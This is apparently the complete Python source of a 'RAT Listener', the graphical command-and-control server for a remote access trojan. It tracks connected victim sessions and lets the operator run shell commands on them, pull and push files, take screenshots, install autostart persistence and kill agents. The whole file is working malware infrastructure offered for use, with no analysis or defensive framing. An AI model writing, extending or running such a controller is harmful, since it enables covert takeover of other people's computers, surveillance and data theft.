from __future__ import annotations

import hashlib
import hmac
import json
import os
import queue
import socket
import ssl
import struct
import subprocess
import sys
import threading
import tkinter as tk
from tkinter import filedialog, messagebox, simpledialog, ttk

MSG = 1
CHUNK = 2
HDR = struct.Struct(">BI")
CHUNK_SIZE = 64 * 1024
MAX_FRAME = 32 * 1024 * 1024

BG = "#0f1115"
PANEL = "#171b23"
FG = "#e6edf3"
ACCENT = "#3b82f6"
ERR = "#ff7b72"
WARN = "#d29922"
OK = "#7ee787"
DIM = "#8b949e"

CERT_DIR = os.path.join(os.path.expanduser("~"), ".hackerai-listener")


def pack_frame(ftype: int, payload: bytes = b"") -> bytes:
    return HDR.pack(ftype, len(payload)) + payload


def recv_exact(sock: socket.socket, n: int) -> bytes:
    buf = bytearray()
    while len(buf) < n:
        chunk = sock.recv(min(n - len(buf), 65536))
        if not chunk:
            raise ConnectionError("peer closed connection")
        buf.extend(chunk)
    return bytes(buf)


def recv_frame(sock: socket.socket):
    ftype, length = HDR.unpack(recv_exact(sock, HDR.size))
    if length > MAX_FRAME:
        raise ValueError(f"frame too large: {length}")
    payload = recv_exact(sock, length) if length else b""
    return ftype, payload


def ensure_cert():
    os.makedirs(CERT_DIR, mode=0o700, exist_ok=True)
    cert = os.path.join(CERT_DIR, "listener.crt")
    key = os.path.join(CERT_DIR, "listener.key")
    if os.path.exists(cert) and os.path.exists(key):
        return cert, key
    subprocess.run(
        ["openssl", "req", "-x509", "-newkey", "rsa:3072",
         "-keyout", key, "-out", cert, "-days", "30", "-nodes",
         "-subj", "/CN=localhost"],
        check=True, capture_output=True,
    )
    os.chmod(key, 0o600)
    return cert, key


def cert_fingerprint(cert_path: str) -> str:
    with open(cert_path, "rb") as fh:
        pem = fh.read()
    der = ssl.PEM_cert_to_DER_cert(pem.decode())
    return hashlib.sha256(der).hexdigest()


class Session:
    def __init__(self, listener: "Listener", raw_sock: socket.socket, addr):
        self.listener = listener
        self.addr = addr
        self.sock = raw_sock
        self.lock = threading.Lock()
        self._idlock = threading.Lock()
        self._idc = 0
        self.id = listener.next_session_id()
        self.info = {}
        self.alive = True
        self._closed = False
        self.receiving = {}
        self.send_files = {}
        self.log_lines = []

    def new_id(self) -> int:
        with self._idlock:
            self._idc += 1
            return self._idc

    def start(self):
        threading.Thread(target=self._run, daemon=True).start()

    def _run(self):
        reason = ""
        try:
            if self.listener.tls_ctx is not None:
                self.sock.settimeout(10)
                self.sock = self.listener.tls_ctx.wrap_socket(self.sock, server_side=True)
            else:
                self.sock.settimeout(10)
            self.sock.settimeout(None)
            self._handshake()
            self._loop()
        except Exception as exc:
            reason = str(exc) or exc.__class__.__name__
        finally:
            self.close(reason)

    def _handshake(self):
        ftype, payload = recv_frame(self.sock)
        if ftype != MSG:
            raise ValueError("protocol error during handshake")
        hello = json.loads(payload)
        if hello.get("op") != "hello":
            raise ValueError("expected hello")
        nonce = str(hello.get("nonce", ""))
        expect = hmac.new(self.listener.secret.encode(),
                          ("hello:" + nonce).encode(), hashlib.sha256).hexdigest()
        if not hmac.compare_digest(expect, str(hello.get("mac", ""))):
            raise ValueError("bad agent secret")
        self.info = {
            "agent_id": str(hello.get("agent_id", "")),
            "hostname": str(hello.get("hostname", "")),
            "user": str(hello.get("user", "")),
            "os": str(hello.get("os", "")),
            "arch": str(hello.get("arch", "")),
            "pid": str(hello.get("pid", "")),
        }
        mac = hmac.new(self.listener.secret.encode(),
                       ("welcome:" + nonce).encode(), hashlib.sha256).hexdigest()
        self.send_msg({"op": "welcome", "mac": mac, "session": self.id})
        self.listener.register(self)
        self.listener.emit("session_new", self)

    def _loop(self):
        while self.alive:
            ftype, payload = recv_frame(self.sock)
            if ftype == MSG:
                try:
                    msg = json.loads(payload)
                except ValueError:
                    continue
                self._on_msg(msg)
            elif ftype == CHUNK:
                self._on_chunk(payload)

    def _on_msg(self, msg):
        op = msg.get("op")
        if op == "result":
            self.listener.emit("result", self.id, msg)
        elif op in ("download_start", "blob_start"):
            tid = msg.get("tid")
            target = self.receiving.get(tid)
            if target is None:
                target = {"fh": None, "path": None, "name": "",
                          "size": None, "remaining": None}
                self.receiving[tid] = target
            size = int(msg.get("size", 0) or 0)
            target["size"] = size
            target["remaining"] = size
            target["name"] = str(msg.get("name", ""))
            if size <= 0:
                self._finish_receive(tid)
        elif op == "upload_ready":
            tid = msg.get("tid")
            threading.Thread(target=self._send_chunks, args=(tid,),
                             daemon=True).start()
        elif op == "push":
            self.listener.emit("push", self.id, msg)

    def _on_chunk(self, payload):
        if len(payload) < 4:
            return
        tid = struct.unpack(">I", payload[:4])[0]
        data = payload[4:]
        target = self.receiving.get(tid)
        if target is None:
            return
        fh = target.get("fh")
        if fh is not None:
            fh.write(data)
        rem = target.get("remaining")
        if rem is not None:
            target["remaining"] = rem - len(data)
            if target["remaining"] <= 0:
                self._finish_receive(tid)

    def _finish_receive(self, tid):
        target = self.receiving.pop(tid, None)
        if not target:
            return
        fh = target.get("fh")
        if fh is not None:
            try:
                fh.close()
            except OSError:
                pass
        self.listener.emit("recv_done", self.id, target.get("path"))

    def send_msg(self, obj) -> bool:
        if not self.alive:
            return False
        try:
            data = json.dumps(obj, separators=(",", ":")).encode()
            with self.lock:
                self.sock.sendall(pack_frame(MSG, data))
            return True
        except OSError:
            self.close("send failed")
            return False

    def _send_chunk(self, tid: int, data: bytes):
        with self.lock:
            self.sock.sendall(pack_frame(CHUNK, struct.pack(">I", tid) + data))

    def start_upload(self, local_path: str, remote_path: str):
        if not self.alive:
            return "session closed"
        try:
            fh = open(local_path, "rb")
            size = os.path.getsize(local_path)
        except OSError as exc:
            return str(exc)
        tid = self.new_id()
        self.send_files[tid] = {"fh": fh}
        ok = self.send_msg({"op": "upload", "id": self.new_id(), "tid": tid,
                            "path": remote_path, "size": size})
        if not ok:
            info = self.send_files.pop(tid, None)
            if info:
                info["fh"].close()
            return "send failed"
        return None

    def _send_chunks(self, tid):
        info = self.send_files.pop(tid, None)
        if not info:
            return
        fh = info["fh"]
        try:
            while True:
                block = fh.read(CHUNK_SIZE)
                if not block:
                    break
                self._send_chunk(tid, block)
        except OSError:
            self.close("upload failed")
        finally:
            try:
                fh.close()
            except OSError:
                pass

    def start_download(self, remote_path: str, local_path: str):
        if not self.alive:
            return "session closed"
        try:
            fh = open(local_path, "wb")
        except OSError as exc:
            return str(exc)
        tid = self.new_id()
        self.receiving[tid] = {"fh": fh, "path": local_path, "size": None,
                               "remaining": None, "name": ""}
        if not self.send_msg({"op": "download", "id": self.new_id(),
                              "tid": tid, "path": remote_path}):
            target = self.receiving.pop(tid, None)
            if target:
                target["fh"].close()
            return "send failed"
        return None

    def start_screenshot(self, local_path: str):
        if not self.alive:
            return "session closed"
        try:
            fh = open(local_path, "wb")
        except OSError as exc:
            return str(exc)
        tid = self.new_id()
        self.receiving[tid] = {"fh": fh, "path": local_path, "size": None,
                               "remaining": None, "name": ""}
        if not self.send_msg({"op": "screenshot", "id": self.new_id(), "tid": tid}):
            target = self.receiving.pop(tid, None)
            if target:
                target["fh"].close()
            return "send failed"
        return None

    def close(self, reason=""):
        if self._closed:
            return
        self._closed = True
        self.alive = False
        try:
            self.sock.shutdown(socket.SHUT_RDWR)
        except OSError:
            pass
        try:
            self.sock.close()
        except OSError:
            pass
        for target in list(self.receiving.values()):
            fh = target.get("fh")
            if fh is not None:
                try:
                    fh.close()
                except OSError:
                    pass
        self.receiving.clear()
        for info in list(self.send_files.values()):
            try:
                info["fh"].close()
            except OSError:
                pass
        self.send_files.clear()
        self.listener.unregister(self.id)
        self.listener.emit("session_closed", self.id, reason)


class Listener:
    def __init__(self, host: str, port: int, secret: str, q: queue.Queue):
        self.host = host
        self.port = port
        self.secret = secret
        self.q = q
        self.sessions = {}
        self.lock = threading.Lock()
        self.stop_evt = threading.Event()
        self.tls_ctx = None
        self.srv = None
        self._sid_lock = threading.Lock()
        self._sid = 0

    def emit(self, kind, *args):
        self.q.put((kind,) + args)

    def next_session_id(self):
        with self._sid_lock:
            self._sid += 1
            return self._sid

    def register(self, sess: Session):
        with self.lock:
            self.sessions[sess.id] = sess

    def unregister(self, sid: int):
        with self.lock:
            self.sessions.pop(sid, None)

    def start(self, tls=True):
        raw = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        raw.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        raw.bind((self.host, self.port))
        raw.listen(64)
        raw.settimeout(0.5)
        self.srv = raw
        if tls:
            try:
                cert, key = ensure_cert()
                ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
                ctx.minimum_version = ssl.TLSVersion.TLSv1_2
                ctx.load_cert_chain(cert, key)
                self.tls_ctx = ctx
                self.emit("sys", f"[*] TLS enabled — agent pin: --pin {cert_fingerprint(cert)}")
            except Exception as exc:
                self.tls_ctx = None
                self.emit("sys", f"[!] TLS unavailable ({exc}); running plaintext")
        threading.Thread(target=self._accept_loop, daemon=True).start()

    def _accept_loop(self):
        while not self.stop_evt.is_set():
            try:
                conn, addr = self.srv.accept()
            except socket.timeout:
                continue
            except OSError:
                break
            try:
                conn.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
                conn.setsockopt(socket.SOL_SOCKET, socket.SO_KEEPALIVE, 1)
            except OSError:
                pass
            Session(self, conn, addr).start()

    def stop(self):
        self.stop_evt.set()
        if self.srv:
            try:
                self.srv.close()
            except OSError:
                pass
        with self.lock:
            live = list(self.sessions.values())
        for sess in live:
            sess.close("listener stopped")


class App:
    def __init__(self, root: tk.Tk):
        self.root = root
        self.q = queue.Queue()
        self.listener = None
        self.sessions = {}
        self.active_id = None
        self.boot_log = []
        self.hist = []
        self.hist_pos = 0
        self._closing = False
        root.title("RAT Listener")
        root.configure(bg=BG)
        root.geometry("1280x780")
        root.minsize(980, 600)
        self.build_ui()
        self.pump()

    def _style(self):
        st = ttk.Style(self.root)
        try:
            st.theme_use("clam")
        except tk.TclError:
            pass
        st.configure(".", background=BG, foreground=FG)
        st.configure("TFrame", background=BG)
        st.configure("Panel.TFrame", background=PANEL)
        st.configure("TLabel", background=PANEL, foreground=FG)
        st.configure("TButton", background="#242b38", foreground=FG, borderwidth=0, padding=(10, 5))
        st.map("TButton",
               background=[("active", "#344057"), ("disabled", "#1a1e26")],
               foreground=[("disabled", DIM)])
        st.configure("Accent.TButton", background=ACCENT, foreground="#ffffff")
        st.map("Accent.TButton", background=[("active", "#2563eb")])
        st.configure("TCheckbutton", background=PANEL, foreground=FG)
        st.map("TCheckbutton", background=[("active", PANEL)])
        st.configure("TEntry", fieldbackground="#0d1117", foreground=FG,
                     bordercolor="#2a3240", lightcolor="#2a3240", darkcolor="#2a3240")
        st.configure("Treeview", background="#10141b", fieldbackground="#10141b",
                     foreground=FG, rowheight=24, borderwidth=0)
        st.configure("Treeview.Heading", background="#1c222d", foreground=DIM, relief="flat")
        st.map("Treeview", background=[("selected", "#274060")])
        st.configure("Vertical.TScrollbar", background="#242b38",
                     troughcolor="#10141b", borderwidth=0, arrowcolor=FG)

    def build_ui(self):
        self._style()
        root = self.root

        top = ttk.Frame(root, style="Panel.TFrame", padding=(10, 8))
        top.pack(fill="x")

        ttk.Label(top, text="Bind").pack(side="left")
        self.host_var = tk.StringVar(value="0.0.0.0")
        ttk.Entry(top, textvariable=self.host_var, width=14).pack(side="left", padx=(6, 10))

        ttk.Label(top, text="Port").pack(side="left")
        self.port_var = tk.StringVar(value="8080")
        ttk.Entry(top, textvariable=self.port_var, width=6).pack(side="left", padx=(6, 10))

        ttk.Label(top, text="Secret").pack(side="left")
        self.secret_var = tk.StringVar(value="")
        ttk.Entry(top, textvariable=self.secret_var, width=24, show="\u2022").pack(
            side="left", padx=(6, 10))

        self.tls_var = tk.BooleanVar(value=True)
        ttk.Checkbutton(top, text="TLS", variable=self.tls_var).pack(side="left", padx=(0, 10))

        self.start_btn = ttk.Button(top, text="Start listener", style="Accent.TButton",
                                    command=self.start_listener)
        self.start_btn.pack(side="left")
        self.stop_btn = ttk.Button(top, text="Stop", command=self.stop_listener,
                                   state="disabled")
        self.stop_btn.pack(side="left", padx=(6, 0))

        body = tk.PanedWindow(root, orient="horizontal", bg=BG, sashwidth=4,
                              bd=0, relief="flat")
        body.pack(fill="both", expand=True, padx=10, pady=(8, 4))

        left = ttk.Frame(body)
        body.add(left, width=380)
        ttk.Label(left, text="Sessions").pack(anchor="w", pady=(0, 4))
        cols = ("id", "user", "host", "os", "ip")
        heads = {"id": "#", "user": "User", "host": "Host", "os": "OS", "ip": "IP"}
        widths = {"id": 40, "user": 70, "host": 110, "os": 96, "ip": 92}
        self.tree = ttk.Treeview(left, columns=cols, show="headings", selectmode="browse")
        for c in cols:
            self.tree.heading(c, text=heads[c])
            self.tree.column(c, width=widths[c], anchor="w", stretch=(c == "host"))
        vs = ttk.Scrollbar(left, orient="vertical", command=self.tree.yview)
        self.tree.configure(yscrollcommand=vs.set)
        self.tree.pack(side="left", fill="both", expand=True)
        vs.pack(side="left", fill="y")
        self.tree.bind("<<TreeviewSelect>>", self.on_select)

        right = ttk.Frame(body)
        body.add(right)

        tb = ttk.Frame(right, style="Panel.TFrame", padding=(8, 6))
        tb.pack(fill="x")
        self.session_buttons = []
        for label, cb in (
            ("Info", self.act_info),
            ("Screenshot", self.act_screenshot),
            ("Download\u2026", self.act_download),
            ("Upload\u2026", self.act_upload),
            ("Persist", self.act_persist),
            ("Kill agent", self.act_kill),
        ):
            btn = ttk.Button(tb, text=label, command=cb, state="disabled")
            btn.pack(side="left", padx=(0, 6))
            self.session_buttons.append(btn)

        cf = ttk.Frame(right)
        cf.pack(fill="both", expand=True, pady=(6, 6))
        self.console = tk.Text(cf, bg="#0b0e13", fg=FG, relief="flat", wrap="word",
                               font="TkFixedFont", state="disabled", insertbackground=FG,
                               padx=10, pady=8, borderwidth=0, highlightthickness=0)
        cs = ttk.Scrollbar(cf, orient="vertical", command=self.console.yview)
        self.console.configure(yscrollcommand=cs.set)
        self.console.pack(side="left", fill="both", expand=True)
        cs.pack(side="left", fill="y")
        self.console.tag_config("cmd", foreground="#79c0ff")
        self.console.tag_config("out", foreground="#d6e2f0")
        self.console.tag_config("err", foreground=ERR)
        self.console.tag_config("sys", foreground=WARN)
        self.console.tag_config("ok", foreground=OK)

        bottom = ttk.Frame(right, style="Panel.TFrame", padding=(8, 6))
        bottom.pack(fill="x")
        self.cmd_var = tk.StringVar()
        self.cmd_entry = ttk.Entry(bottom, textvariable=self.cmd_var, state="disabled")
        self.cmd_entry.pack(side="left", fill="x", expand=True, padx=(0, 6))
        self.cmd_entry.bind("<Return>", lambda ev: self.do_send())
        self.cmd_entry.bind("<Up>", lambda ev: self.hist_move(-1))
        self.cmd_entry.bind("<Down>", lambda ev: self.hist_move(1))
        self.send_btn = ttk.Button(bottom, text="Send", command=self.do_send, state="disabled")
        self.send_btn.pack(side="left")

        self.status_var = tk.StringVar(value="Idle")
        tk.Label(root, textvariable=self.status_var, bg="#0b0e13", fg=DIM, anchor="w",
                 padx=10, pady=4, font="TkFixedFont").pack(fill="x", side="bottom")

        root.protocol("WM_DELETE_WINDOW", self.on_close)

    def pump(self):
        if self._closing:
            return
        while True:
            try:
                ev = self.q.get_nowait()
            except queue.Empty:
                break
            try:
                self.handle_event(ev)
            except Exception as exc:
                print(f"[ui] {exc}", file=sys.stderr)
        if not self._closing:
            self.root.after(40, self.pump)

    def handle_event(self, ev):
        kind = ev[0]
        if kind == "sys":
            self.sys_msg(str(ev[1]))
        elif kind == "session_new":
            sess: Session = ev[1]
            self.sessions[sess.id] = sess
            info = sess.info
            omodel = info.get("os", "")
            short = omodel.split()[0][:16] if omodel else ""
            self.tree.insert("", "end", iid=str(sess.id),
                             values=(sess.id, info.get("user", ""), info.get("hostname", ""),
                                     short, sess.addr[0]))
            text = (f"[+] session #{sess.id} {info.get('user')}@{info.get('hostname')} "
                    f"from {sess.addr[0]} ({omodel})\n")
            sess.log_lines.append(("ok", text))
            self.status(f"Session #{sess.id} connected")
            if self.active_id is None:
                self.tree.selection_set(str(sess.id))
                self.tree.focus(str(sess.id))
                self.on_select()
            elif sess.id == self.active_id:
                self.append_line(sess, "ok", text)
            self._update_session_widgets()
        elif kind == "session_closed":
            sid, reason = ev[1], ev[2]
            sess = self.sessions.pop(sid, None)
            if sess:
                text = f"[!] session #{sid} closed{': ' + reason if reason else ''}\n"
                self.boot_log.append(("sys", text))
                if len(self.boot_log) > 500:
                    del self.boot_log[:250]
                if sess.id == self.active_id:
                    self.active_id = None
                    if self.tree.exists(str(sid)):
                        self.tree.selection_remove(str(sid))
                    self.render_active()
                if self.tree.exists(str(sid)):
                    self.tree.delete(str(sid))
                self.status(f"Session #{sid} closed")
            self._update_session_widgets()
        elif kind == "result":
            sid, msg = ev[1], ev[2]
            sess = self.sessions.get(sid)
            if not sess:
                return
            if msg.get("ok"):
                out = msg.get("stdout") or ""
                err = msg.get("stderr") or ""
                if out:
                    self.append_line(sess, "out", out if out.endswith("\n") else out + "\n")
                if err:
                    self.append_line(sess, "err", err if err.endswith("\n") else err + "\n")
                if msg.get("note"):
                    self.append_line(sess, "ok", str(msg["note"]) + "\n")
            else:
                self.append_line(sess, "err",
                                 "[!] " + str(msg.get("error", "request failed")) + "\n")
        elif kind == "recv_done":
            sid, path = ev[1], ev[2]
            sess = self.sessions.get(sid)
            if sess and path:
                self.append_line(sess, "ok", f"[+] file saved to {path}\n")
        elif kind == "push":
            sid, msg = ev[1], ev[2]
            sess = self.sessions.get(sid)
            if sess:
                self.append_line(sess, "sys", f"[push] {msg}\n")

    def active_session(self):
        return self.sessions.get(self.active_id)

    def on_select(self, _evt=None):
        sel = self.tree.selection()
        if not sel:
            return
        try:
            sid = int(sel[0])
        except ValueError:
            return
        self.active_id = sid
        if sid in self.sessions:
            self.render_active()
        self._update_session_widgets()

    def render_active(self):
        self.console.configure(state="normal")
        self.console.delete("1.0", "end")
        for tag, text in self.boot_log:
            self.console.insert("end", text, tag)
        sess = self.active_session()
        if sess:
            for tag, text in sess.log_lines:
                self.console.insert("end", text, tag)
        self.console.see("end")
        self.console.configure(state="disabled")

    def append_line(self, sess: Session, tag: str, text: str):
        sess.log_lines.append((tag, text))
        if sess.id == self.active_id:
            self.console.configure(state="normal")
            self.console.insert("end", text, tag)
            self.console.see("end")
            self.console.configure(state="disabled")

    def sys_msg(self, text: str):
        line = text if text.endswith("\n") else text + "\n"
        sess = self.active_session()
        if sess:
            self.append_line(sess, "sys", line)
        else:
            self.boot_log.append(("sys", line))
            if len(self.boot_log) > 500:
                del self.boot_log[:250]
            self.render_active()

    def status(self, text: str):
        self.status_var.set(text)

    def _update_session_widgets(self):
        live = self.active_session() is not None
        state = "normal" if live else "disabled"
        for btn in self.session_buttons:
            btn.configure(state=state)
        self.cmd_entry.configure(state=state)
        self.send_btn.configure(state=state)

    def start_listener(self):
        if self.listener:
            return
        host = self.host_var.get().strip() or "0.0.0.0"
        try:
            port = int(self.port_var.get())
        except ValueError:
            messagebox.showerror("Invalid port", "Port must be a number")
            return
        secret = self.secret_var.get()
        if len(secret) < 4:
            messagebox.showerror("Secret required",
                                 "Set a shared secret (min 4 chars), matching agent --secret")
            return
        lst = Listener(host, port, secret, self.q)
        try:
            lst.start(tls=bool(self.tls_var.get()))
        except OSError as exc:
            messagebox.showerror("Bind failed", str(exc))
            return
        self.listener = lst
        self.start_btn.configure(state="disabled")
        self.stop_btn.configure(state="normal")
        self.status(f"Listening on {host}:{port}")
        self.sys_msg(f"[*] listener started on {host}:{port} "
                     f"({'TLS' if lst.tls_ctx else 'plaintext'})")

    def stop_listener(self):
        lst = self.listener
        if not lst:
            return
        self.listener = None
        lst.stop()
        self.start_btn.configure(state="normal")
        self.stop_btn.configure(state="disabled")
        self.status("Idle")
        self.sys_msg("[*] listener stopped")

    def on_close(self):
        self._closing = True
        if self.listener:
            try:
                self.listener.stop()
            except Exception:
                pass
            self.listener = None
        self.root.destroy()

    def do_send(self):
        sess = self.active_session()
        cmd = self.cmd_var.get().strip()
        if not sess or not cmd:
            return
        self.cmd_var.set("")
        self.hist.append(cmd)
        self.hist_pos = len(self.hist)
        self.append_line(sess, "cmd",
                         f"[{sess.info.get('user')}@{sess.info.get('hostname')}]$ {cmd}\n")
        if not sess.send_msg({"op": "shell", "id": sess.new_id(), "cmd": cmd}):
            self.append_line(sess, "err", "[!] failed to send command\n")
        self.cmd_entry.focus_set()

    def hist_move(self, delta: int):
        if not self.hist:
            return "break"
        self.hist_pos = max(0, min(len(self.hist), self.hist_pos + delta))
        if self.hist_pos == len(self.hist):
            self.cmd_var.set("")
        else:
            self.cmd_var.set(self.hist[self.hist_pos])
        return "break"

    def act_info(self):
        sess = self.active_session()
        if sess:
            sess.send_msg({"op": "info", "id": sess.new_id()})
            self.append_line(sess, "sys", "[*] requesting system info\u2026\n")

    def act_screenshot(self):
        sess = self.active_session()
        if not sess:
            return
        path = filedialog.asksaveasfilename(
            title="Save screenshot", defaultextension=".png",
            initialfile=f"{sess.info.get('hostname', 'agent')}-screen.png")
        if not path:
            return
        err = sess.start_screenshot(path)
        if err:
            messagebox.showerror("Screenshot failed", err)

    def act_download(self):
        sess = self.active_session()
        if not sess:
            return
        remote = simpledialog.askstring("Download remote file",
                                        "Remote path on agent:", parent=self.root)
        if not remote or not remote.strip():
            return
        remote = remote.strip()
        name = os.path.basename(remote.rstrip("/\\")) or "download.bin"
        local = filedialog.asksaveasfilename(title="Save as", initialfile=name)
        if not local:
            return
        err = sess.start_download(remote, local)
        if err:
            messagebox.showerror("Download failed", err)
        else:
            self.append_line(sess, "sys", f"[*] downloading {remote}\u2026\n")

    def act_upload(self):
        sess = self.active_session()
        if not sess:
            return
        local = filedialog.askopenfilename(title="Upload file to agent")
        if not local:
            return
        name = os.path.basename(local)
        remote = simpledialog.askstring("Upload",
                                        "Destination path on agent:",
                                        initialvalue=name, parent=self.root)
        if not remote or not remote.strip():
            return
        err = sess.start_upload(local, remote.strip())
        if err:
            messagebox.showerror("Upload failed", err)
        else:
            self.append_line(sess, "sys", f"[*] uploading to {remote.strip()}\u2026\n")

    def act_persist(self):
        sess = self.active_session()
        if not sess:
            return
        if not messagebox.askyesno(
                "Install persistence",
                f"Install autostart on {sess.info.get('hostname')}?\n"
                "(Startup folder on Windows, XDG autostart on Linux)"):
            return
        sess.send_msg({"op": "persist", "id": sess.new_id()})
        self.append_line(sess, "sys", "[*] installing persistence\u2026\n")

    def act_kill(self):
        sess = self.active_session()
        if not sess:
            return
        if not messagebox.askyesno(
                "Kill agent",
                f"Tell agent on {sess.info.get('hostname')} to exit?"):
            return
        sess.send_msg({"op": "exit", "id": sess.new_id()})


def main():
    import argparse
    ap = argparse.ArgumentParser(add_help=True)
    ap.add_argument("--host")
    ap.add_argument("--port", type=int, default=8080)
    ap.add_argument("--secret")
    ap.add_argument("--no-tls", action="store_true")
    opts, _unknown = ap.parse_known_args()

    root = tk.Tk()
    app = App(root)
    if opts.host:
        app.host_var.set(opts.host)
    if opts.port:
        app.port_var.set(str(opts.port))
    if opts.secret:
        app.secret_var.set(opts.secret)
    if opts.no_tls:
        app.tls_var.set(False)
    root.mainloop()


if __name__ == "__main__":
    main()
